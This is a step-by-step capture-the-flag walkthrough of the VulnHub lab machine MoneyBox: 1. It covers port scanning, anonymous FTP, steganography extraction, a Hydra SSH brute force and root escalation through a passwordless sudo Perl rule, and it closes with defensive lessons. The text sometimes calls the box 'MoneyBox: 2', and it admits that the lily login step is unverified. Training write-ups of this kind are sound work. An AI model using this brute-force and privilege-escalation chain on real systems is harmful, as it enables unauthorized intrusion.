# MoneyBox: 1 — Step-by-Step CTF Walkthrough

> **Platform:** VulnHub  
> **Target:** MoneyBox: 1  
> **Difficulty:** Easy  
> **Main Topics:** FTP Enumeration, Steganography, SSH Brute Force, Linux Privilege Escalation  
> **Objective:** Gain initial access to the target machine, escalate privileges to root, and retrieve the final flag.

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Web Application and FTP Enumeration](#2-web-application-and-ftp-enumeration)
3. [Credential Discovery](#3-credential-discovery)
4. [Initial Access](#4-initial-access)
5. [Post-Exploitation](#5-post-exploitation)
6. [Privilege Escalation](#6-privilege-escalation)
7. [Root Flag](#7-root-flag)
8. [Attack Path Summary](#8-attack-path-summary)
9. [Skills and Tools Demonstrated](#9-skills-and-tools-demonstrated)
10. [Conclusion](#10-conclusion)

---

## 1. Reconnaissance

### 1.1 Target Discovery

The first step was to identify active hosts within the local virtual network using `netdiscover`.

```bash
sudo netdiscover -r 192.168.56.0/24
```

**Result:**

The target machine was discovered at the following IP address:

```text
Target IP: 192.168.56.113
```

> **Note:** The IP addresses of the attacker and target machines may differ depending on the virtual network configuration.

### 1.2 Port Scanning and Service Enumeration

A full TCP port scan was performed using Nmap to identify open ports, determine service versions, and run default NSE scripts.

```bash
sudo nmap -sC -sV -p- 192.168.56.113
```

![Nmap scan results](./src/nmap.png)

**Scan results:**

```text
21/tcp open  ftp     vsftpd 3.0.3
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.56.108
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 1
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0         1093656 Feb 26  2021 trytofind.jpg

22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 1e:30:ce:72:81:e0:a2:3d:5c:28:88:8b:12:ac:fa:ac (RSA)
|   256 01:9d:fa:fb:f2:06:37:c0:12:fc:01:8b:24:8f:53:ae (ECDSA)
|_  256 2f:34:b3:d0:74:b4:7f:8d:17:d2:37:b1:2e:32:f7:eb (ED25519)

80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: MoneyBox
|_http-server-header: Apache/2.4.38 (Debian)
```

**Discovered services:**

| Port | Service | Version / Details |
|---|---|---|
| 21/tcp | FTP | vsftpd 3.0.3, Anonymous Login allowed |
| 22/tcp | SSH | OpenSSH 7.9p1 |
| 80/tcp | HTTP | Apache 2.4.38 |

The most interesting finding is the FTP service, which allows anonymous authentication and exposes a file named `trytofind.jpg`.

This provides a potential starting point for further enumeration.

---

## 2. Web Application and FTP Enumeration

### 2.1 Web Application Enumeration

After accessing the web server at `http://192.168.56.113`, no immediately useful information was identified on the main page.

The next step was to enumerate available directories and files.

The `dirb` utility was used:

```bash
dirb http://192.168.56.113:80
```

![DIRB scan results](./src/dirb.png)

**Discovered resource:**

- `/blogs`

After navigating to `http://192.168.56.113/blogs/`, a comment in the HTML source code revealed a hint pointing to another directory: `/S3cr3t-T3xt`.

![Blogs page HTML comment](./src/blogscomment.png)

Navigating to the following URL:

```text
http://192.168.56.113/S3cr3t-T3xt/
```

revealed another HTML comment containing a potential password:

```html
<!--..Secret Key 3xtr4ctd4t4 -->
```

![S3cr3t-T3xt page](./src/secrettextPage.png)

**Discovered information:**

```text
Secret Key: 3xtr4ctd4t4
```

This value may be useful when analyzing files discovered on the FTP server.

### 2.2 FTP Access and File Retrieval

During the Nmap scan, anonymous FTP authentication was identified as enabled.

Connect to the FTP server:

```bash
ftp 192.168.56.113
```

Authentication details:

```text
login: anonymous
password: ''
```

After successfully connecting, list the available files:

```text
dir
```

The following file was found:

```text
trytofind.jpg
```

Download it to the attacker machine:

```text
get trytofind.jpg
```

![Downloading the file from FTP](./src/getFTPfile.png)

### 2.3 Analyzing trytofind.jpg

Opening the downloaded image did not reveal any obvious hidden information.

![trytofind.jpg image](./src/trytofind.jpg)

However, the filename and the previously discovered password suggested checking the image for embedded data.

For this purpose, use `steghide`:

```bash
steghide extract -sf trytofind.jpg
```

The utility prompts for a passphrase. Use the value discovered in the HTML comment:

```text
3xtr4ctd4t4
```

![Steghide extraction](./src/steghide.png)

After successful extraction, a file named `data.txt` was obtained.

Display its contents:

```bash
cat data.txt
```

![Contents of data.txt](./src/datatxt.png)

The file contains a hint indicating that the user `renu` has a weak password.

This provides a direction for further investigation of the SSH service.

---

## 3. Credential Discovery

### 3.1 Brute-Forcing the renu Account

The previous stage revealed that the user `renu` might be using a weak password.

To test this, use Hydra with the `rockyou.txt` wordlist.

```bash
hydra -l renu -P /usr/share/wordlists/rockyou.txt -f 192.168.56.113 ssh
```

![Hydra results](./src/hydra.png)

**Result:**

The password for the `renu` account was successfully identified:

```text
Username: renu
Password: 987654321
```

The recovered credentials can now be used to test SSH access.

---

## 4. Initial Access

### 4.1 Connecting to the Target via SSH

Use the discovered credentials to connect to the target machine:

```bash
ssh renu@192.168.56.113
```

![SSH connection as renu](./src/sshrenu.png)

After successful authentication, access to the target system was obtained under the `renu` account.

### 4.2 Retrieving the First Flag

The first flag was found in the user's home directory:

```text
/home/renu
```

![First user flag](./src/flag1.png)

**Result:** The first user flag was successfully retrieved.

---

## 5. Post-Exploitation

### 5.1 Analyzing SSH Keys and Command History

During further enumeration, the following file was discovered:

```text
/home/lily/.ssh/authorized_keys
```

It contains a public SSH key associated with the `renu` user.

Additionally, the `.bash_history` file contained information indicating that the `renu` user had interacted with the `lily` home directory.

![authorized_keys analysis](./src/authorizedkey.png)

These artifacts suggest a possible path to accessing another local account through SSH.

### 5.2 Accessing the lily Account

To test SSH access to the `lily` account, execute:

```bash
ssh lily@192.168.56.113
```

![SSH connection as lily](./src/lily.png)

After successful authentication, access to the `lily` account was obtained.

> **Note:** The authentication mechanism used for this transition should be confirmed against the actual exploitation results. The presence of a public key in `authorized_keys` alone does not establish that this key was used during the SSH connection.

### 5.3 Retrieving the Second Flag

The second flag was found in the following home directory:

```text
/home/lily/
```

![Second user flag](./src/user2.txt.png)

**Result:** The second user flag was successfully retrieved.

---

## 6. Privilege Escalation

### 6.1 Enumerating Sudo Permissions

After obtaining access to the `lily` account, the next step was to check which commands could be executed with elevated privileges.

Run:

```bash
sudo -l
```

![sudo -l results](./src/sudol.png)

**Result:**

The output showed that the `lily` user was allowed to execute the Perl interpreter as `root` without entering a password.

This configuration is potentially dangerous because Perl can execute system commands.

### 6.2 Gaining Root Access Through Perl

The sudo permission can be abused to execute Perl code with root privileges.

Run the following command:

```bash
sudo perl -e 'exec "/bin/bash";'
```

**Command breakdown:**

- `sudo` executes the specified command with root privileges, provided this is allowed by the sudoers configuration.
- `perl` starts the Perl interpreter.
- `-e` instructs Perl to execute the code supplied directly in the command line.
- `exec "/bin/bash"` replaces the Perl process with a Bash shell.

Since Perl is executed through `sudo`, the new shell inherits root privileges.

![Perl privilege escalation](./src/perl.png)

**Result:**

An interactive shell with root privileges was obtained.

Verify the current user and privileges:

```bash
whoami
id
```

Expected output:

```text
root
```

---

## 7. Root Flag

After successfully escalating privileges, navigate to the root user's home directory:

```bash
cd /root
```

Read the final flag:

```bash
cat .root.txt
```

![Root flag](./src/roottxt.png)

**Result:**

The final flag was successfully retrieved.

**CTF Status: Completed — Root Access Obtained.**

---

## 8. Attack Path Summary

The MoneyBox: 2 challenge involved a sequence of enumeration, credential discovery, initial access, post-exploitation, and privilege escalation activities.

| Stage | Action | Result |
|---|---|---|
| 1. Reconnaissance | Network and port scanning | FTP, SSH, and HTTP services identified |
| 2. Enumeration | Web application analysis | Hidden directory and password discovered |
| 3. FTP Enumeration | Anonymous FTP access | `trytofind.jpg` retrieved |
| 4. Steganography | Image analysis with Steghide | `data.txt` extracted |
| 5. Credential Discovery | Password brute force with Hydra | `renu` credentials recovered |
| 6. Initial Access | SSH connection | Access obtained as `renu` |
| 7. Post-Exploitation | SSH key and Bash history analysis | Potential path to the `lily` account identified |
| 8. Lateral Movement | SSH connection as `lily` | Second user flag retrieved |
| 9. Privilege Escalation | Sudo permission enumeration and Perl execution | Root access obtained |
| 10. Flag Collection | Reading `/root/.root.txt` | Final flag retrieved |

**Attack flow:**

```text
Target Discovery
       |
       v
Nmap Enumeration
       |
       v
Anonymous FTP Access
       |
       v
Download trytofind.jpg
       |
       v
Steganography (Steghide)
       |
       v
Extract data.txt
       |
       v
Hydra SSH Brute Force
       |
       v
SSH Access: renu
       |
       v
SSH Key / Bash History Analysis
       |
       v
SSH Access: lily
       |
       v
sudo -l
       |
       v
Perl Privilege Escalation
       |
       v
Root Access
       |
       v
Root Flag
```

---

## 9. Skills and Tools Demonstrated

### 9.1 Skills Demonstrated

- **Network Reconnaissance:** Identifying active hosts and scanning network services.
- **Service Enumeration:** Analyzing open ports, service versions, and configurations.
- **FTP Enumeration:** Identifying anonymous access and retrieving files from an FTP server.
- **Web Enumeration:** Discovering hidden directories and analyzing HTML comments.
- **Steganography Analysis:** Extracting hidden data from image files.
- **Credential Discovery:** Identifying and testing account credentials.
- **SSH Access:** Establishing remote access to a Linux system through SSH.
- **Linux Post-Exploitation:** Analyzing home directories, SSH keys, and command history.
- **Privilege Escalation:** Enumerating sudo permissions and abusing an unrestricted interpreter execution rule.

### 9.2 Tools Used

| Tool | Purpose |
|---|---|
| Netdiscover | Identifying active hosts on the network |
| Nmap | Port scanning and service enumeration |
| DIRB | Web directory and file enumeration |
| FTP | Connecting to the FTP server and retrieving files |
| Steghide | Extracting hidden information from images |
| Hydra | SSH password brute force |
| SSH | Remote access to the Linux target |
| Perl | Executing commands through an allowed interpreter for privilege escalation |

---

## 10. Conclusion

The MoneyBox: 2 challenge demonstrated a complete Linux compromise chain, starting with network reconnaissance and service enumeration and ending with root-level access.

The key stages involved exploiting anonymous FTP access, discovering hidden information within an image, recovering user credentials, analyzing local system artifacts, and abusing an overly permissive sudo configuration.

### Key Security Takeaways

1. **FTP:** Anonymous FTP access can expose internal files and sensitive information. Access should be restricted and unnecessary anonymous authentication disabled.
2. **Web Application:** Hidden directories and HTML comments may expose sensitive information. Credentials and secrets should never be stored in publicly accessible source code.
3. **Steganography:** Files that appear harmless may contain embedded data. Unexpected files should be examined during security investigations.
4. **Authentication:** Weak passwords create a significant risk of account compromise through dictionary attacks. Strong passwords and appropriate authentication controls should be enforced.
5. **SSH:** Poor SSH key management and inadequate account isolation can facilitate unauthorized access between user accounts.
6. **Sudo Configuration:** Allowing users to execute interpreters with unrestricted root privileges can result in complete system compromise. Sudo permissions should follow the principle of least privilege.

**Final Result:** Successfully obtained access to the `renu` and `lily` accounts, escalated privileges to `root`, and retrieved the final flag.

---

**Platform:** VulnHub  
**Machine:** MoneyBox: 1  
**Status:** Completed  
**Result:** Root Access Obtained